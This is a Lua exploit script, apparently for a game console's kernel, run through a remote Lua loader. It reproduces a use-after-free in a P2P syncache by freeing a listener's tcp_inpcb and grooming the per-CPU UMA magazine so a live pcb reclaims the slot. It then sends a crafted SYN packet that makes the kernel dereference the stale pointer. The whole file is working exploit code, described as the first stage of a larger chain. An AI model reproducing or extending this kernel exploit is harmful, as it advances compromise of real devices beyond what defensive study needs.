-- S1 Stage A: reproduce the P2P syncache UAF ORACLE in the GAME process (remote_lua_loader, pid 80).
-- Port of net_s1_mag.js (WebKit) magazine-aware reclaim to sequential Lua syscalls.
-- Bug: syncache entry keeps an unreferenced pointer to the listener inpcb at sc+0x98; closing the listener
-- frees that tcp_inpcb (0x1d8 zone); a later duplicate SYN makes syncache_respond deref the stale sc+0x98.
--   recv1>0  = baseline SYN-ACK (listener alive) => inject/trigger path works.
--   recv2>0  = SYN-ACK reflected AFTER close => freed slot reused by a LIVE pcb => UAF FIRED in pid 80.
-- NON-DESTRUCTIVE: in-zone reclaim (real pcbs), no corruption, no fire. Survivable + repeatable.
-- Run: python3 send_lua.py 192.168.48.93 9026 s1_stageA.lua

syscall.resolve({
  getpid = 20, socket = 97, bind = 104, listen = 106, close = 6,
  sendto = 133, recvfrom = 29, nanosleep = 240, cpuset_setaffinity = 488,
})

local AF_INET, SOCK_DGRAM, P2P = 2, 2, 10
local MSG_DONTWAIT = 0x80
local P, S, Q, P2PUDP = 0x5000, 0x1234, 0x6001, 3658
local ND, NF, NR = 14, 7, 20   -- drain allocbucket / fillers freed with L1 (>= wm 6) / reclaim allocs

local function num(x) if type(x) == "number" then return x end return x:tonumber() end
local function errstr() if get_error_string then return tostring(get_error_string()) end return "?" end

local function sin(port)
  local s = memory.alloc(16)
  for i = 0, 15 do memory.write_byte(s + i, 0) end
  memory.write_byte(s + 0, 16)                  -- sin_len
  memory.write_byte(s + 1, AF_INET)             -- sin_family
  memory.write_byte(s + 2, math.floor(port / 256) % 256)  -- sin_port hi (network order)
  memory.write_byte(s + 3, port % 256)                    -- sin_port lo
  memory.write_byte(s + 4, 127)                 -- 127.0.0.1
  memory.write_byte(s + 7, 1)
  return s
end

local function injbuf()
  local b = { 0xff, 0x87, math.floor(S / 256) % 256, S % 256, math.floor(P / 256) % 256, P % 256,
              0x11, 0x11, 0x11, 0x11, 0, 0, 0, 0, 0x50, 0x02, 0xff, 0xff, 0, 0, 0, 0 }
  local p = memory.alloc(#b)
  for i = 1, #b do memory.write_byte(p + i - 1, b[i]) end
  return p, #b
end

local function nsleep(ns)
  local ts = memory.alloc(16); memory.write_qword(ts, 0); memory.write_qword(ts + 8, ns)
  syscall.nanosleep(ts, 0)
end

local function hex(p, n)
  local s = ""
  for i = 0, n - 1 do s = s .. string.format("%02x", num(memory.read_byte(p + i))) end
  return s
end

function main()
  print("[S1A] pid=" .. num(syscall.getpid()) .. " fw=" .. tostring(FW_VERSION))
  -- pin to core 0 so free + reclaim hit the same per-CPU UMA magazine (tcp_inpcb 0x1d8 zone)
  local mask = memory.alloc(16); memory.write_qword(mask, 0); memory.write_qword(mask + 8, 0)
  memory.write_byte(mask, 1)
  print("[S1A] pin core0 ret=" .. num(syscall.cpuset_setaffinity(3, 1, -1, 16, mask)))
  local injp, injl = injbuf()
  local sinP, sinQ, sinU = sin(P), sin(Q), sin(P2PUDP)

  -- U beacon socket + L1 P2P listener
  local u = num(syscall.socket(AF_INET, SOCK_DGRAM, 0))
  print("[S1A] u=" .. u .. " bind=" .. num(syscall.bind(u, sinQ, 16)))
  local l1 = num(syscall.socket(AF_INET, P2P, 0))
  print("[S1A] l1=" .. l1 .. " bind=" .. num(syscall.bind(l1, sinP, 16)) .. " listen=" .. num(syscall.listen(l1, 1)))

  -- baseline: inject SYN, wait, recv the SYN-ACK
  local i1 = num(syscall.sendto(u, injp, injl, 0, sinU, 16))
  nsleep(20000000)
  local rb1 = memory.alloc(64)
  local recv1 = num(syscall.recvfrom(u, rb1, 64, MSG_DONTWAIT, 0, 0))
  print(string.format("[S1A] inject1=%d recv1=%d %s", i1, recv1, recv1 > 0 and hex(rb1, math.min(recv1, 16)) or ""))

  -- magazine-aware reclaim: drain allocbucket (keep open)
  for _ = 1, ND do syscall.socket(AF_INET, P2P, 0) end
  -- alloc NF fillers, keep fds
  local fillers = {}
  for i = 1, NF do fillers[i] = num(syscall.socket(AF_INET, P2P, 0)) end
  -- free L1 + all fillers together => magazine count = NF+1 (>= wm 6) => servable
  local cl = num(syscall.close(l1))
  for i = 1, NF do syscall.close(fillers[i]) end
  -- reclaim: alloc NR => magazine swapped to allocbucket => pop LIFO => L1's slot handed back
  for _ = 1, NR do syscall.socket(AF_INET, P2P, 0) end
  print("[S1A] close(l1)=" .. cl .. " reclaim done (ND=" .. ND .. " NF=" .. NF .. " NR=" .. NR .. ")")

  -- relisten L2 on P, re-trigger the UAF deref
  local l2 = num(syscall.socket(AF_INET, P2P, 0))
  local l2b = num(syscall.bind(l2, sinP, 16)); local l2l = num(syscall.listen(l2, 1))
  print("[S1A] l2=" .. l2 .. " bind=" .. l2b .. " listen=" .. l2l)
  local i2 = num(syscall.sendto(u, injp, injl, 0, sinU, 16))
  nsleep(20000000)
  local rb2 = memory.alloc(64)
  local recv2 = num(syscall.recvfrom(u, rb2, 64, MSG_DONTWAIT, 0, 0))
  print(string.format("[S1A] inject2=%d recv2=%d %s", i2, recv2, recv2 > 0 and hex(rb2, math.min(recv2, 16)) or ""))

  print(string.format("[S1A] VERDICT path=%s UAF=%s",
    recv1 > 0 and "OK" or "NO-BASELINE",
    recv2 > 0 and "FIRED (reused freed tcp_inpcb after close)" or "silent"))
  print("[S1A] done")
end
main()
